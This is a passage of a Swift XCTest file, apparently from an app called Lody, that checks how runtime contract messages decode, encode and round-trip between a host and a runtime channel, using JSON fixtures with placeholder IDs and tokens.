import Foundation
import XCTest
import LodyCore
#if canImport(WebKit)
import LodyRuntime
import WebKit
#endif

final class RuntimeContractTests: XCTestCase {
  private typealias Contract = RuntimeContract

  func testStreamsGrantSupportsOptionalRouteOfferWithoutChangingTheGateway() throws {
    let base = #"{"token":"test","gatewayBaseUrl":"https://gateway.example","expiresIn":300}"#
    let old = try JSONDecoder().decode(Contract.Grant.self, from: Data(base.utf8))
    XCTAssertNil(old.routeCandidates)
    var offered = old
    offered.routeCandidates = ["tokyo"]
    let encoded = try JSONEncoder().encode(offered)
    let decoded = try JSONDecoder().decode(Contract.Grant.self, from: encoded)
    XCTAssertEqual(decoded.routeCandidates, ["tokyo"])
    XCTAssertEqual(decoded.gatewayBaseUrl, old.gatewayBaseUrl)
  }

  func testMachineOfferCarriesExplicitApproval() throws {
    let claim = try JSONDecoder().decode(Contract.E2eeMachineOfferResult.self, from: Data(
      #"{"status":"claimed","offer":"signed","expiresAt":1234,"machineId":"m","confirmationSummary":"123","machineLocation":"Studio"}"#.utf8))
    XCTAssertEqual(claim.offer, "signed")
    XCTAssertEqual(claim.expiresAt, 1234)
    let approve = Contract.E2eeMachineOfferParams(operation: .approve, workspaceId: "w", offerId: "id",
      machineId: claim.machineId, confirmationSummary: claim.confirmationSummary, machineLocation: claim.machineLocation)
    let encoded = try JSONEncoder().encode(approve)
    XCTAssertEqual(try JSONDecoder().decode(Contract.E2eeMachineOfferParams.self, from: encoded), approve)
    XCTAssertEqual(approve.confirmationSummary, "123")
    XCTAssertEqual(approve.machineLocation, "Studio")
  }

  private static func fixtures(_ name: String) throws -> [String] {
    let url = URL(fileURLWithPath: #filePath)
      .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
      .deletingLastPathComponent()
      .appendingPathComponent("cloud-runtime/contract/fixtures/\(name).json")
    let items = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(contentsOf: url)) as? [Any])
    return try items.map { String(decoding: try JSONSerialization.data(withJSONObject: $0), as: UTF8.self) }
  }

  private static func json(_ text: String) throws -> [String: Contract.JSONValue] {
    try JSONDecoder().decode([String: Contract.JSONValue].self, from: Data(text.utf8))
  }

  private static func stringValue(_ value: Contract.JSONValue?) -> String? {
    guard case .string(let text) = value else { return nil }
    return text
  }

  private static func objectValue(_ value: Contract.JSONValue?) -> [String: Contract.JSONValue]? {
    guard case .object(let object) = value else { return nil }
    return object
  }

  @MainActor
  private final class Harness {
    var posts: [String] = []
    var timers: [@MainActor () -> Void] = []
    var ids: [String]
    init(ids: [String] = []) { self.ids = ids }
  }

  @MainActor
  private static func channel(_ harness: Harness, generation: Int = 3) -> RuntimeChannel {
    RuntimeChannel(
      generation: generation,
      post: { harness.posts.append($0) },
      schedule: { _, work in harness.timers.append(work) },
      makeID: { harness.ids.isEmpty ? UUID().uuidString : harness.ids.removeFirst() }
    )
  }

  @MainActor
  private static func posted(_ harness: Harness, count: Int) async {
    for _ in 0..<100 where harness.posts.count < count { await Task.yield() }
  }

  private static func onMainActor(_ body: @MainActor @Sendable () async throws -> Void) async throws {
    try await body()
  }

  func testRuntimeFixturesDecodeAsTypedInbound() throws {
    let decoded = try Self.fixtures("to-host").map { try JSONDecoder().decode(Contract.Envelope.self, from: Data($0.utf8)) }
    let github = Contract.PromptShortcutProject.github(.init(repository: "lody/app"))
    let readme = Contract.PromptShortcutTarget.file(.init(project: github, path: "README.md"))
    let entry = Contract.PromptShortcutIndexEntry(v: 1, id: "shortcut-1", workspaceId: "workspace-1", ownerUserId: "user-1",
      name: "Summarize", slug: "summarize", scope: .init(), revision: "rev-1",
      createdAt: 1_700_000_000_000, updatedAt: 1_700_000_000_000, bodyDocId: "body-1", dependencySummary: [])
    let saved = Contract.PromptShortcutIndexEntry(v: 1, id: "shortcut-2", workspaceId: "workspace-1", ownerUserId: "user-1",
      name: "Review", slug: "review", scope: .init(project: github), revision: "rev-2",
      createdAt: 1_700_000_000_000, updatedAt: 1_700_000_000_000, bodyDocId: "body-2", dependencySummary: [readme])
    let role = Contract.AgentRoleItem(id: "role-1", ownerUserId: "user-1", visibility: .workspace, name: "Reviewer",
      description: "", promptPrefix: "Review carefully", revision: 1, updatedAt: 1_700_000_000_000,
      targets: [.init(machineId: "machine-1", agentConfigId: "agent-1", machineName: "Studio", agentName: "Claude", state: .configured)])
    let sonnet = Contract.CapabilityChoice(id: "sonnet", name: "Sonnet")
    let standard = Contract.CapabilityChoice(id: "default", name: "Default")
    let options = Contract.CreationOptions(availability: .online, sessionId: "session-new",
      project: .init(id: "machine-1:local:p1", machineId: "machine-1", name: "App", rootPath: "/Users/dev/app"),
      agents: [.init(id: "agent-1", name: "Claude", machineId: "machine-1", machineName: "Studio", cliType: "builtin", agentType: "claude")],
      capabilities: [.init(machineId: "machine-1", cliType: "builtin", agentType: "claude", models: [sonnet], modes: [standard],
        legacyModes: [standard], reasoningEfforts: ["sonnet": ["low", "high"]], configOptions: [
          .select(.init(id: "model", name: "Model", category: "model", options: [sonnet], currentValue: "sonnet")),
          .boolean(.init(id: "fast", name: "Fast mode", options: [], currentValue: false)),
        ], steer: true)])
    let shareEntry = Contract.ShareEntry(shareId: "share-1", rootSessionId: "session-1", publisherUserId: "user-1",
      status: .active, revision: 2, credentialVersion: 1, selectedSourceIds: ["session-1"], canManage: true, canRevoke: true)
    let simulatorUdid = "00000000-0000-4000-8000-000000000001"
    let created = Contract.CreatedSession(id: "00000000-0000-4000-8000-000000000002", machineId: "machine-1", title: "Fix login",
      status: "idle", archived: false, pinned: false, projectId: "machine-1:local:p1", createdAt: "2026-10-24T00:00:00.000Z",
      cliType: "builtin", agentType: "claude")
    let editAttachments: [Contract.EditAttachment] = [
      .image(.init(editId: "original:0", fileName: "shot.png", mimeType: "image/png", sizeBytes: 2048, imageId: "image-1",
        width: 640, height: 480)),
      .file(.init(editId: "original:1", fileName: "notes.md", mimeType: "text/markdown", sizeBytes: 12, fileId: "file-1",
        sha256: "abc123", textPreview: true, transport: "r2", uploadedAt: 1_700_000_000_000)),
    ]
    XCTAssertEqual(decoded.map(\.gen), Array(repeating: 3, count: 100))
    XCTAssertEqual(decoded.map(\.message), [
      .result(id: "req-hello", .hello(.init(protocol: 1, methods: ["hello", "ensureSession"]))),
      .result(id: "req-ensure", .ensureSession(.init())),
      .error(id: "req-ensure", method: "ensureSession", .init(code: "session_not_ready", retryable: false)),
      .request(id: "req-grant", .grant(.init())),
      .event(.catalog(.init(catalog: #"{"projects":[]}"#, revision: 4))),
      .request(id: "req-github", .githubMentions(.init(workspaceId: "workspace-1", repoFullName: "lody/app"))),
      .request(id: "req-share-revoke", .shareRequest(.api(.init(
        workspaceId: "workspace-1",
        args: .revoke(.init(args: .init(shareId: "share-1", expectedRevision: 2)))
      )))),
      .event(.shareProgress(.init(editorId: "ios-share-1", phase: .uploading, percent: 40))),
      .event(.machinePresence(.init(state: .live, onlineMachineIds: ["machine-1"]))),
      .event(.synced(.init(revision: 4, streams: 2))),
      .event(.syncError(.init(reason: .networkOrAuth, stream: "meta"))),
      .event(.sessionSubscriptions(.init(ids: ["session-1", "session-2"], reserved: ["session-2"]))),
      .event(.session(.init(sessionId: "session-1", session: #"{"v":1,"history":[]}"#, synced: true,
        historyAnchorId: "turn-1", backgroundWork: .init(id: "task-1", state: .receiving)))),
      .event(.sessionCache(.init(sessionId: "session-2", session: #"{"v":1,"history":[]}"#, synced: false))),
      .event(.sessionCache(.init(sessionId: "session-2", backgroundWork: .init(id: "task-2", state: .failed)))),
      .event(.diagnostic(.init(stage: "bootstrap_ok", stream: "meta"))),
      .result(id: "req-start", .start(.init())),
      .error(id: "req-start", method: "start", .init(code: "invalid_params", retryable: false, detail: "workspaceId: Too small")),
      .result(id: "req-restore", .restoreSessions(.init())),
      .result(id: "req-restore-none", .restoreSessions(.init())),
      .result(id: "req-active", .setActive(.init())),
      .result(id: "req-open", .openSession(.init())),
      .result(id: "req-close", .closeSession(.init())),
      .result(id: "req-release", .releaseReserve(.init())),
      .result(id: "req-ping", .ping(.init())),
      .result(id: "req-shortcuts", .promptShortcuts(.list(.init(entries: [entry])))),
      .result(id: "req-settings", .remoteSettings(.init(settings: [
        .init(kind: .machine, id: "machine-1", name: "Studio", readOnly: false),
      ]))),
      .result(id: "req-roles", .agentRoles(.init(roles: [role], agents: [
        .init(id: "agent-1", name: "Claude", machineId: "machine-1", machineName: "Studio", cliType: "builtin", agentType: "claude"),
      ]))),
      .result(id: "req-mentions", .mentionCatalog(.init(items: [
        .init(path: "session-2", name: "Fix login", kind: .session, subtitle: "app", insertText: "@session:session-2"),
      ], truncated: false, incomplete: false))),
      .result(id: "req-shortcut-save", .promptShortcuts(.save(.init(entry: saved)))),
      .error(id: "req-settings", method: "remoteSettings", .init(code: "setting_read_only", retryable: false)),
      .error(id: "req-roles", method: "agentRoles", .init(code: "role_conflict", retryable: false)),
      .error(id: "req-shortcuts", method: "promptShortcuts", .init(code: "workspace_changed", retryable: false)),
      .error(id: "req-mentions", method: "mentionCatalog", .init(code: "metadata_not_ready", retryable: false)),
      .result(id: "req-options", .creationOptions(options)),
      .error(id: "req-options", method: "creationOptions", .init(code: "project_unavailable", retryable: false)),
      .result(id: "req-projects-browse", .localProjects(.directory(.init(path: "/Users/dev", parentPath: "/Users",
        entries: [.init(name: "app", absolutePath: "/Users/dev/app")], truncated: true, nextCursor: "cursor-2")))),
      .result(id: "req-projects-add", .localProjects(.project(.init(project: .init(id: "machine-1:local:p2",
        machineId: "machine-1", name: "Docs", rootPath: "/Users/dev/docs"))))),
      .error(id: "req-projects-browse", method: "localProjects", .init(code: "machine_unavailable", retryable: false)),
      .result(id: "req-sharing", .sessionSharing(.state(.init(entry: shareEntry, url: "https://share.lody.ai/s/share-1#secret",
        candidates: [.init(id: "session-1", title: "Launch notes")], selected: ["session-1"], pending: false)))),
      .result(id: "req-sharing-close", .sessionSharing(.closed(.init()))),
      .error(id: "req-sharing", method: "sessionSharing", .init(code: "share_busy", retryable: false)),
      .result(id: "req-preview", .sessionPreview(.init(url: "https://quiet-river.trycloudflare.com/?__lody_preview_token=synthetic"))),
      .result(id: "req-preview-denied", .sessionPreview(.init(error: "backend_rejected", status: 400))),
      .result(id: "req-simulator", .iosSimulatorControl(.init(type: "ios-simulator/control_response", sessionId: "session-1",
        success: true, preview: .init(operationId: "op-1", udid: simulatorUdid, phase: .booting, transport: .remote)))),
      .result(id: "req-simulator-old", .iosSimulatorControl(.init(error: "unsupported", capabilities: ["previewControl": 1]))),
      .error(id: "req-simulator", method: "iosSimulatorControl", .init(code: "metadata_not_ready", retryable: false)),
      .result(id: "req-emulator", .androidEmulatorControl(.init(type: "android-emulator/control_response", sessionId: "session-1",
        success: true, preview: .init(operationId: "op-2", id: "Pixel_8", phase: .booting, transport: .remote)))),
      .result(id: "req-emulator-old", .androidEmulatorControl(.init(error: "unsupported", capabilities: ["previewControl": 1]))),
      .result(id: "req-item-detail", .itemDetail(.init(itemId: "tool-1", rev: 3, blocks: [
        .object(["type": .string("diff"), "path": .string("src/app.ts"), "oldText": .string("a\n"), "newText": .string("b\n")]),
        .object(["type": .string("terminal_output"), "output": .string("ok"),
          "exitStatus": .object(["exitCode": .number(0), "signal": .null])]),
      ], rawInput: .init(value: .object(["command": .string("ls")])), rawOutput: .init(value: .null),
        options: [.init(optionId: "allow", name: "Allow", kind: "allow_once")], truncated: true, nextCursor: "4"))),
      .error(id: "req-item-detail", method: "itemDetail", .init(code: "item_not_found", retryable: false)),
      .result(id: "req-turn-diff", .turnDiff(.ok(.init(base: .turn, path: "src/app.ts",
        old: .init(kind: .text, text: "a\n"), new: .init(kind: .missing, text: ""), add: 0, del: 1)))),
      .result(id: "req-file-diff", .fileDiff(.unavailable(.init(base: .current, path: "src/app.ts",
        reason: "not_tracked", message: "File is outside the repository")))),
      .result(id: "req-workspace-changes", .workspaceChanges(.ok(.init(base: "main", files: [
        .init(path: "README.md", add: 1, del: 0, kind: .modified), .init(path: "src/new.ts"),
      ])))),
      .result(id: "req-read-file", .readFile(.ok(.init(path: "README.md", kind: .text, text: "# Hello\n", bytes: 8)))),
      .result(id: "req-read-file-binary", .readFile(.ok(.init(path: "logo.png", kind: .binary, base64: "iVBORw0KGgo=",
        mimeType: "image/png", bytes: 8)))),
      .result(id: "req-read-file-missing", .readFile(.error(.init(path: "missing.md", code: "not_found")))),
      .result(id: "req-list-dir", .listDir(.init(entries: [.init(name: "components", type: .directory),
        .init(name: "app.ts", type: .file)], truncated: false))),
      .error(id: "req-list-dir", method: "listDir", .init(code: "project_unavailable", retryable: false)),
      .result(id: "req-create-session", .createSession(.created(.init(session: created)))),
      .result(id: "req-delete-session", .deleteSession(.init(sessionIds: ["session-1", "session-3"]))),
      .result(id: "req-archive-session", .archiveSession(.init())),
      .result(id: "req-pin-session", .pinSession(.init())),
      .result(id: "req-mark-read", .markSessionRead(.init())),
      .result(id: "req-rename-session", .renameSession(.init())),
      .result(id: "req-turn-quota", .checkTurnQuota(.notSent(.init(reason: .freeSessionTurnLimitReached)))),
      .result(id: "req-send-turn", .sendTurn(.accepted(.init(id: "00000000-0000-4000-8000-000000000003")))),
      .result(id: "req-edit-read", .editSession(.ready(.init(id: "turn-1", text: "Hello", attachments: editAttachments)))),
      .result(id: "req-edit-send", .editSession(.accepted(.init(id: "turn-2")))),
      .result(id: "req-control-turn", .controlTurn(.applied(.init()))),
      .result(id: "req-respond-permission", .respondPermission(.init(state: .accepted))),
      .result(id: "req-create-session-quota", .createSession(.rejected(.init(reason: .freeSessionLimitReached)))),
      .result(id: "req-create-session-lost", .createSession(.unknown(.init()))),
      .error(id: "req-delete-session", method: "deleteSession", .init(code: "metadata_not_ready", retryable: false)),
      .error(id: "req-rename-session", method: "renameSession", .init(code: "invalid_session", retryable: false)),
      .result(id: "req-turn-quota-allowed", .checkTurnQuota(.allowed(.init()))),
      .result(id: "req-send-turn-queued", .sendTurn(.queued(.init(id: "00000000-0000-4000-8000-000000000004")))),
      .result(id: "req-send-turn-guide", .sendTurn(.uploaded(.init(id: "00000000-0000-4000-8000-000000000005", awaitingGuide: true)))),
      .result(id: "req-send-turn-lost", .sendTurn(.unknown(.init(id: "00000000-0000-4000-8000-000000000006", reason: "ack_timeout")))),
      .result(id: "req-send-turn-quota", .sendTurn(.notSent(.init(reason: "free_session_turn_limit_reached")))),
      .result(id: "req-edit-stale", .editSession(.notSent(.init(reason: "message_no_longer_editable")))),
      .result(id: "req-edit-lost", .editSession(.unknown(.init()))),
      .result(id: "req-control-stop", .controlTurn(.stopped(.init()))),
      .result(id: "req-control-missed", .controlTurn(.notApplied(.init(reason: "unknown")))),
      .error(id: "req-control-turn", method: "controlTurn", .init(code: "stale_turn", retryable: false)),
      .result(id: "req-respond-stale", .respondPermission(.init(state: .stale))),
      .error(id: "req-respond-permission", method: "respondPermission", .init(code: "invalid_answers", retryable: false)),
      .result(id: "req-probe-schema", .probeSchema(.init(creationOptionsTrial: ["machine-1:local:p1": "ok agents=1 capabilities=1"],
        machines: ["machine-1": .init(otherKeys: ["agentConfig", "project"], capabilities: [.init(key: ["acpCapability", "agent-1"],
          cliType: .string("builtin"), agentType: .string("claude"),
          models: .array([.object(["id": .string("sonnet"), "name": .string("Sonnet")])]), configOptionFields: ["fast"])])]))),
      .error(id: "req-probe-schema", method: "probeSchema", .init(code: "metadata_not_ready", retryable: false)),
      .result(id: "forget-input-1", .forgetPendingInput(.init())),
      .result(id: "req-status-move", .statusViewCommand(.init(writes: 1))),
      .error(id: "req-status-section", method: "statusViewCommand", .init(code: "workspace_not_ready", retryable: true)),
      .result(id: "req-snooze-presets", .snoozePresets(.init(nowMs: 1_763_712_000_000, presets: [
        .init(id: .oneHour, until: 1_763_715_600_000, countdown: "1h"),
        .init(id: .laterToday, until: 1_763_722_800_000, countdown: "3h"),
        .init(id: .tomorrowMorning, until: 1_763_773_200_000, countdown: "17h"),
        .init(id: .nextWeek, until: 1_764_032_400_000, countdown: "4d"),
      ]))),
      .result(id: "req-mark-unread", .markSessionUnread(.init())),
      .result(id: "req-today-list", .todayListDates(.init(workspaceId: "workspace-1", userId: "user-1", dates: ["2026-11-29", "2026-11-28"]))),
      .result(id: "req-today-open", .todayOpenPage(.init(workspaceId: "workspace-1", userId: "user-1", date: "2026-11-29",
        visible: [], isEmpty: true, canUndo: false, canRedo: false, syncState: .syncing, revision: 0))),
      .result(id: "req-today-command", .todayCommand(.init(changed: true, page: .init(
        workspaceId: "workspace-1", userId: "user-1", date: "2026-11-29",
        visible: [.init(id: "0@1", parentId: nil, depth: 0, text: "Plan release", mentions: [], collapsed: false, hasChildren: false, descendantCount: 0)],
        isEmpty: false, canUndo: true, canRedo: false, syncState: .syncing, revision: 1,
        focusIntent: .caret(.init(nodeId: "0@1", offset: 12, toEnd: false))
      )))),
      .result(id: "req-today-close-all", .todayCloseAll(.init())),
      .event(.todayDatesChanged(.init(workspaceId: "workspace-1", userId: "user-1", dates: ["2026-11-29"]))),
      .result(id: "req-path", .streamsPath(.init())),
    ])
  }

  func testE2EEFixturesDecode() throws {
    let inbound = try Self.fixtures("e2ee-to-host").map {
      try JSONDecoder().decode(Contract.Envelope.self, from: Data($0.utf8)).message
    }
    XCTAssertEqual(inbound.count, 6)
    guard case .request(let reqId, .e2eeCustody(.getOrCreateKek(let kek))) = inbound[0] else {
      return XCTFail("Expected e2eeCustody getOrCreateKek")
    }
    XCTAssertEqual(reqId, "host-e2ee-custody-1")
    XCTAssertEqual(kek.accountId, "user-1")
    guard case .request(_, .e2eeCloud(.convex(let convex))) = inbound[1] else {
      return XCTFail("Expected e2eeCloud convex")
    }
    XCTAssertEqual(convex.path, "e2eeWorkspaces:describe")
    guard case .request(_, .e2eeCloud(.snapshot(let snapshot))) = inbound[2] else {
      return XCTFail("Expected e2eeCloud snapshot")
    }
    XCTAssertEqual(snapshot.target, .manifest)
    guard case .request(_, .e2eeAttachmentBlob(.upload(let upload))) = inbound[3] else {
      return XCTFail("Expected e2eeAttachmentBlob upload")
    }
    XCTAssertEqual(upload.kind, .image)
    guard case .result(let resId, .e2eeStatus(let status)) = inbound[4] else {
      return XCTFail("Expected e2eeStatus result")
    }
    XCTAssertEqual(resId, "e2ee-0")
    XCTAssertEqual(status.state, .unlocked)
    guard case .event(.e2eeStateChanged(let event)) = inbound[5] else {
      return XCTFail("Expected e2eeStateChanged event")
    }
    XCTAssertEqual(event.state, .locked)
    XCTAssertEqual(event.requiresRecovery, true)
  }

  func testHostEnvelopesMatchFixtures() async throws {
    try await Self.onMainActor {
      let expected = try Self.fixtures("to-runtime")
      let replies = try Self.fixtures("to-host")
      // Requests take the fixtures' ids in order, so every call meets its own reply.
      let harness = Harness(ids: try expected.compactMap { text in
        let envelope = try Self.json(text)
        return envelope["kind"] == .string("request") ? Self.stringValue(envelope["id"]) : nil
      })
      let channel = Self.channel(harness)

      let hello = Task { try await channel.call(Contract.Calls.Hello.self, .init(protocol: 1, gen: 3)) }
      await Self.posted(harness, count: 1)
      XCTAssertEqual(try Self.json(harness.posts[0]), try Self.json(expected[0]))
      channel.receive(replies[0])
      let helloResult = try await hello.value
      XCTAssertEqual(helloResult.methods, ["hello", "ensureSession"])

      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 2)
      XCTAssertEqual(try Self.json(harness.posts[1]), try Self.json(expected[1]))
      channel.receive(replies[1])
      _ = try await ensure.value

      channel.reply(Contract.HostCalls.Grant.self, id: "req-grant", .init(token: "synthetic", gatewayBaseUrl: "https://gateway.example", expiresIn: 3600))
      XCTAssertEqual(try Self.json(harness.posts[2]), try Self.json(expected[2]))
      channel.fail(id: "req-grant", method: "grant", code: "grant_failed", retryable: true)
      XCTAssertEqual(try Self.json(harness.posts[3]), try Self.json(expected[3]))

      channel.reply(Contract.HostCalls.GithubMentions.self, id: "req-github", .init(
        items: [.init(path: "issue:7", name: "Fix login", kind: .issue, subtitle: "lody/app #7", insertText: "#7")],
        truncated: false, incomplete: false
      ))
      channel.fail(id: "req-github", method: Contract.HostCalls.GithubMentions.method, code: "github_mentions_unavailable")
      channel.reply(Contract.HostCalls.ShareRequest.self, id: "req-share", .init(value: .object([
        "workspaceId": .string("workspace-1"), "userId": .string("user-1"), "page": .array([]),
        "isDone": .bool(true), "continueCursor": .string(""),
      ])))
      channel.reply(Contract.HostCalls.ShareRequest.self, id: "req-share-revoke", .init(value: .null))
      channel.fail(id: "req-share", method: Contract.HostCalls.ShareRequest.method, code: "share_request_failed")

      /// Sends one call and settles it with the fixture reply for its id: its result, else its error.
      /// A request the fixtures never answer gets an error, so no call waits for its long timeout.
      @MainActor
      func roundTrip<C: RuntimeCall>(_ call: C.Type, _ params: C.Params) async throws {
        let count = harness.posts.count + 1
        let task = Task { try await channel.call(call, params) }
        await Self.posted(harness, count: count)
        XCTAssertEqual(harness.posts.count, count, "\(C.method) did not post its request")
        let id = try XCTUnwrap(Self.stringValue(try Self.json(XCTUnwrap(harness.posts.last))["id"]))
        let answers = try replies.filter { Self.stringValue(try Self.json($0)["id"]) == id }
        if let result = try answers.first(where: { try Self.json($0)["kind"] == .string("result") }) {
          channel.receive(result)
          _ = try await task.value
          return
        }
        channel.receive(answers.first ?? #"{"v":1,"gen":3,"kind":"error","id":"\#(id)","method":"\#(C.method)","error":{"code":"unanswered"}}"#)
        _ = try? await task.value
      }
      /// A call whose parameters are the fixture request's own payload.
      @MainActor
      func fixtureTrip<C: RuntimeCall>(_ call: C.Type, _ index: Int) async throws where C.Params: Decodable {
        let payload = try XCTUnwrap(try Self.json(expected[index])["payload"])
        try await roundTrip(call, try JSONDecoder().decode(C.Params.self, from: JSONEncoder().encode(payload)))
      }
    try await roundTrip(Contract.Calls.Start.self, .init(workspaceId: "workspace-1", userId: "user-1", active: true))
    try await roundTrip(Contract.Calls.RestoreSessions.self, .init(ids: ["session-1", "session-2"], current: "session-1", reserved: ["session-2"], historyAnchorId: "turn-1"))
    try await roundTrip(Contract.Calls.RestoreSessions.self, .init(ids: [], current: nil, reserved: []))
    try await roundTrip(Contract.Calls.SetActive.self, .init(active: false))
    try await roundTrip(Contract.Calls.OpenSession.self, .init(sessionId: "session-1", historyAnchorId: "turn-1"))
    try await roundTrip(Contract.Calls.CloseSession.self, .init())
    try await roundTrip(Contract.Calls.ReleaseReserve.self, .init(sessionId: "session-2"))
    try await roundTrip(Contract.Calls.Ping.self, .init())
    let github = Contract.PromptShortcutProject.github(.init(repository: "lody/app"))
    let readme = Contract.PromptShortcutTarget.file(.init(project: github, path: "README.md"))
    let shortcut = Contract.PromptShortcut(v: 1, id: "shortcut-2", workspaceId: "workspace-1", ownerUserId: "user-1",
      name: "Review", slug: "review", scope: .init(project: github), revision: "rev-2",
      createdAt: 1_700_000_000_000, updatedAt: 1_700_000_000_000, prompt: "Review @README.md",
      mentions: [.init(start: 7, end: 17, label: "@README.md", target: readme)])
    try await roundTrip(Contract.Calls.PromptShortcuts.self, .list(.init(workspaceId: "workspace-1", userId: "user-1")))
    try await roundTrip(Contract.Calls.RemoteSettings.self, .init(workspaceId: "workspace-1", userId: "user-1", kind: .machine))
    try await roundTrip(Contract.Calls.AgentRoles.self, .save(.init(workspaceId: "workspace-1", userId: "user-1", id: "role-1",
      base: nil, fields: .init(name: "Reviewer", description: "", promptPrefix: "Review carefully", visibility: .workspace),
      targets: [.init(machineId: "machine-1", agentConfigId: "agent-1")])))
    try await roundTrip(Contract.Calls.MentionCatalog.self, .init(workspaceId: "workspace-1", userId: "user-1",
      category: .session, sessionId: "session-1"))
    try await roundTrip(Contract.Calls.PromptShortcuts.self, .save(.init(workspaceId: "workspace-1", userId: "user-1",
      entry: nil, value: shortcut, bodyDocId: "body-2")))
    try await roundTrip(Contract.Calls.CreationOptions.self, .init(workspaceId: "workspace-1", projectId: "machine-1:local:p1"))
    try await roundTrip(Contract.Calls.LocalProjects.self, .browse(.init(workspaceId: "workspace-1", browserId: "browser-1",
      userId: "user-1", machineId: "machine-1", path: "/Users/dev", cursor: "cursor-1")))
    try await roundTrip(Contract.Calls.SessionSharing.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      editorId: "ios-share-1", action: .publish, selected: ["session-1"]))
    try await roundTrip(Contract.Calls.SessionSharing.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      editorId: "ios-share-1", action: .close))
    try await roundTrip(Contract.Calls.SessionPreview.self, .init(sessionId: "session-1", userId: "user-1", action: .create))
    try await roundTrip(Contract.Calls.IosSimulatorControl.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      userId: "user-1", command: .start(.init(udid: "00000000-0000-4000-8000-000000000001"))))
    try await fixtureTrip(Contract.Calls.AndroidEmulatorControl.self, 28)
    try await roundTrip(Contract.Calls.ItemDetail.self, .init(sessionId: "session-1", entryId: "entry-1", itemId: "tool-1", cursor: "2"))
    try await roundTrip(Contract.Calls.TurnDiff.self, .init(sessionId: "session-1", entryId: "entry-1", path: "src/app.ts"))
    try await roundTrip(Contract.Calls.FileDiff.self, .init(sessionId: "session-1", path: "src/app.ts"))
    try await roundTrip(Contract.Calls.WorkspaceChanges.self, .init(sessionId: "session-1"))
    try await roundTrip(Contract.Calls.ReadFile.self, .init(sessionId: "session-1", path: "README.md"))
    try await roundTrip(Contract.Calls.ListDir.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      relativePath: "src", userId: "user-1"))
    let free = Contract.BillingEntitlement(effectivePlanTier: .free, checkoutPending: false)
    try await roundTrip(Contract.Calls.CreateSession.self, .init(workspaceId: "workspace-1", projectId: "machine-1:local:p1",
      sessionId: "00000000-0000-4000-8000-000000000002", machineId: "machine-1", agentConfigId: "agent-1", userId: "user-1",
      title: "Fix login", billingEntitlement: free))
    try await roundTrip(Contract.Calls.DeleteSession.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      sessionIds: ["session-1", "session-3"]))
    try await roundTrip(Contract.Calls.ArchiveSession.self, .init(workspaceId: "workspace-1", sessionId: "session-1", archived: true))
    try await roundTrip(Contract.Calls.PinSession.self, .init(workspaceId: "workspace-1", sessionId: "session-1", pinned: true))
    try await roundTrip(Contract.Calls.MarkSessionRead.self, .init(workspaceId: "workspace-1", sessionId: "session-1",
      lastReadAt: 1_700_000_000_000))
    try await roundTrip(Contract.Calls.RenameSession.self, .init(workspaceId: "workspace-1", sessionId: "session-1", title: "Renamed"))
    try await roundTrip(Contract.Calls.CheckTurnQuota.self, .init(sessionId: "session-1", billingEntitlement: nil))
    try await roundTrip(Contract.Calls.SendTurn.self, .init(sessionId: "session-1", id: "00000000-0000-4000-8000-000000000003",
      backgroundTaskId: "task-1", queue: false, guide: false, machineId: "machine-1", userId: "user-1", text: "Hello",
      attachmentBlocks: [["type": .string("image"), "imageId": .string("image-1"), "mimeType": .string("image/png"), "sizeBytes": .number(2048)]],
      cliType: "builtin", agentType: "claude", modelId: .init(value: nil), reasoningEffort: .init(value: "high"),
      reasoningEffortConfigId: "reasoning_effort", configOptionValues: ["fast": .bool(true)],
      billingEntitlement: .init(effectivePlanTier: .plus, checkoutPending: false)))
    try await roundTrip(Contract.Calls.EditSession.self, .read(.init(sessionId: "session-1", expectedUserTurnId: "turn-1",
      userId: "user-1", billingEntitlement: nil)))
    try await roundTrip(Contract.Calls.EditSession.self, .send(.init(sessionId: "session-1", expectedUserTurnId: "turn-1", id: "turn-2",
      userId: "user-1", billingEntitlement: free, backgroundTaskId: "task-2", text: "Edited", retainedIds: ["original:0"],
      attachmentBlocks: [])))
    try await roundTrip(Contract.Calls.ControlTurn.self, .init(action: .steer, sessionId: "session-1", machineId: "machine-1",
      turnId: "turn-3", messageId: "turn-4", interrupt: false))
    try await roundTrip(Contract.Calls.RespondPermission.self, .init(sessionId: "session-1", entryId: "entry-1", itemId: "tool-1",
      requestId: "permission-1", optionId: "submit", answers: [
        "Scope": .string("Repository"), "Checks": .array([.string("Lint"), .string("Tests")]),
      ]))
    try await roundTrip(Contract.Calls.ProbeSchema.self, .init(workspaceId: "workspace-1"))
    try await fixtureTrip(Contract.Calls.ForgetPendingInput.self, 48)
    for index in 49...51 { try await fixtureTrip(Contract.Calls.StatusViewCommand.self, index) }
    try await fixtureTrip(Contract.Calls.SnoozePresets.self, 52)
    try await fixtureTrip(Contract.Calls.MarkSessionUnread.self, 53)
    try await fixtureTrip(Contract.Calls.TodayListDates.self, 54)
    try await fixtureTrip(Contract.Calls.TodayOpenPage.self, 55)
    try await fixtureTrip(Contract.Calls.TodayCommand.self, 56)
    try await fixtureTrip(Contract.Calls.TodayCloseAll.self, 57)
    try await roundTrip(Contract.Calls.StreamsPath.self, .init(
      revision: 2, foreground: true, available: true, constrained: false, expensive: true, transport: .cellular))
      XCTAssertEqual(harness.posts.count, expected.count)
      for index in 4..<expected.count {
        XCTAssertEqual(try Self.json(harness.posts[index]), try Self.json(expected[index]))
      }
    }
  }

  func testRuntimeErrorRejectsCallWithItsCode() async throws {
    try await Self.onMainActor {
      let replies = try Self.fixtures("to-host")
      let harness = Harness(ids: ["req-ensure"])
      let channel = Self.channel(harness)
      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 1)
      channel.receive(replies[2])
      do {
        _ = try await ensure.value
        XCTFail("expected failure")
      } catch let failure as RuntimeFailure {
        XCTAssertEqual(failure, RuntimeFailure(code: "session_not_ready"))
      }
    }
  }

  func testCancellingEnsureStopsWaitingAndIgnoresLateReplies() async throws {
    try await Self.onMainActor {
      let harness = Harness(ids: ["req-ensure"])
      let channel = Self.channel(harness)
      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 1)
